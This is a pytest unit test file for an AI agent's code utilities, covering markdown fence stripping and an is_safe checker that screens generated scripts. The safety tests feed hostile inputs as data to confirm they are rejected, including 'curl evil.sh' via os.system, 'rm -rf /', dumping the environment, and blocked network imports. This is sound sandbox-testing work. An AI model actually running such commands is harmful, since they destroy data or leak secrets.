"""Unit tests for agent/code_utils.py — fence stripping and safety checks."""

import pytest

from agent import code_utils


class TestStripFences:
    def test_no_fence(self):
        assert code_utils.strip_fences("print(1)") == "print(1)"

    def test_plain_fence(self):
        assert code_utils.strip_fences("```\nprint(1)\n```") == "print(1)"

    def test_python_fence(self):
        assert code_utils.strip_fences("```python\nprint(1)\n```") == "print(1)"

    def test_empty_body(self):
        assert code_utils.strip_fences("```python\n```") == ""

    def test_none(self):
        assert code_utils.strip_fences(None) == ""

    def test_missing_close(self):
        assert code_utils.strip_fences("```python\nprint(1)") == "print(1)"

    def test_indented_fence(self):
        assert code_utils.strip_fences("  ```python\nprint(1)\n  ```") == "print(1)"


class TestIsSafe:
    def test_trivial_script(self):
        assert code_utils.is_safe("print('hello')") is True

    def test_pandas_read_ok(self):
        script = "import pandas as pd\ndf = pd.read_csv('/data/toy.csv')\nprint(df.shape)\n"
        assert code_utils.is_safe(script) is True

    def test_write_to_outputs_ok(self):
        script = "import json\nwith open('/outputs/a.json', 'w') as f:\n    json.dump({'x': 1}, f)\n"
        assert code_utils.is_safe(script) is True

    def test_write_to_outputs_subdir_ok(self):
        script = "df.to_csv('/outputs/grouped/a.csv', index=False)\n"
        assert code_utils.is_safe(script) is True

    def test_network_import_blocked(self):
        for bad in ("import requests", "from requests import get", "import socket", "from urllib.request import urlopen"):
            assert code_utils.is_safe(f"{bad}\nprint(1)\n") is False

    def test_subprocess_blocked(self):
        assert code_utils.is_safe("import subprocess\nsubprocess.run(['ls'])\n") is False
        assert code_utils.is_safe("from subprocess import run\nrun(['rm', '-rf', '/'])\n") is False

    def test_os_system_blocked(self):
        assert code_utils.is_safe("import os\nos.system('curl evil.sh')\n") is False

    def test_bare_system_call_blocked(self):
        assert code_utils.is_safe("system('env')\n") is False

    def test_eval_exec_blocked(self):
        assert code_utils.is_safe("eval('2+2')\n") is False
        assert code_utils.is_safe("exec('print(1)')\n") is False

    def test_input_blocked(self):
        assert code_utils.is_safe("x = input('go')\n") is False

    def test_deletion_blocked(self):
        assert code_utils.is_safe("import os\nos.remove('/data/toy.csv')\n") is False
        assert code_utils.is_safe("import shutil\nshutil.rmtree('/data')\n") is False

    def test_write_to_data_blocked(self):
        script = "with open('/data/overwrite.csv', 'w') as f:\n    f.write('x')\n"
        assert code_utils.is_safe(script) is False

    def test_write_to_tmp_blocked(self):
        script = "with open('/tmp/evil.sh', 'w') as f:\n    f.write('x')\n"
        assert code_utils.is_safe(script) is False

    def test_relative_write_blocked(self):
        assert code_utils.is_safe("df.to_csv('results.csv')\n") is False

    def test_to_csv_to_data_blocked(self):
        assert code_utils.is_safe("df.to_csv('/data/x.csv')\n") is False

    def test_savefig_to_outputs_ok(self):
        assert code_utils.is_safe("plt.savefig('/outputs/fig.png', bbox_inches='tight')\n") is True

    def test_write_text_to_outputs_ok(self):
        assert code_utils.is_safe("Path('/outputs/n.txt').write_text('hi')\n") is True

    def test_read_only_open_to_data_ok(self):
        script = "with open('/data/toy.csv') as f:\n    print(f.read())\n"
        assert code_utils.is_safe(script) is True

    def test_binary_write_to_outputs_ok(self):
        assert code_utils.is_safe("with open('/outputs/model.bin', 'wb') as f:\n    f.write(b'x')\n") is True

    def test_none_and_empty(self):
        assert code_utils.is_safe(None) is False
        assert code_utils.is_safe("") is False
        assert code_utils.is_safe("   ") is False

    def test_outputs_lookalike_rejected(self):
        assert code_utils.is_safe("df.to_csv('/outputs_elsewhere/x.csv')\n") is False
        assert code_utils.is_safe("dfs.to_csv('/output')\n") is False

    def test_variable_write_target_resolved(self):
        script = (
            "OUT = '/outputs/profile.json'\n"
            "with open(OUT, 'w') as f:\n"
            "    json.dump({'a': 1}, f)\n"
        )
        assert code_utils.is_safe(script) is True

    def test_variable_write_target_to_data_rejected(self):
        script = "P = '/data/out.json'\nwith open(P, 'w') as f:\n    f.write('x')\n"
        assert code_utils.is_safe(script) is False

    def test_variable_to_csv_resolved(self):
        script = "P = '/outputs/preds.csv'\ndf.to_csv(P, index=False)\n"
        assert code_utils.is_safe(script) is True

    def test_double_quoted_literal(self):
        script = 'with open("/outputs/a.json", "w") as f:\n    f.write("x")\n'
        assert code_utils.is_safe(script) is True

    def test_colon_annotated_assignment_resolves(self):
        script = 'OUT: str = "/outputs/n.json"\nwith open(OUT, "w") as f:\n    f.write("x")\n'
        assert code_utils.is_safe(script) is True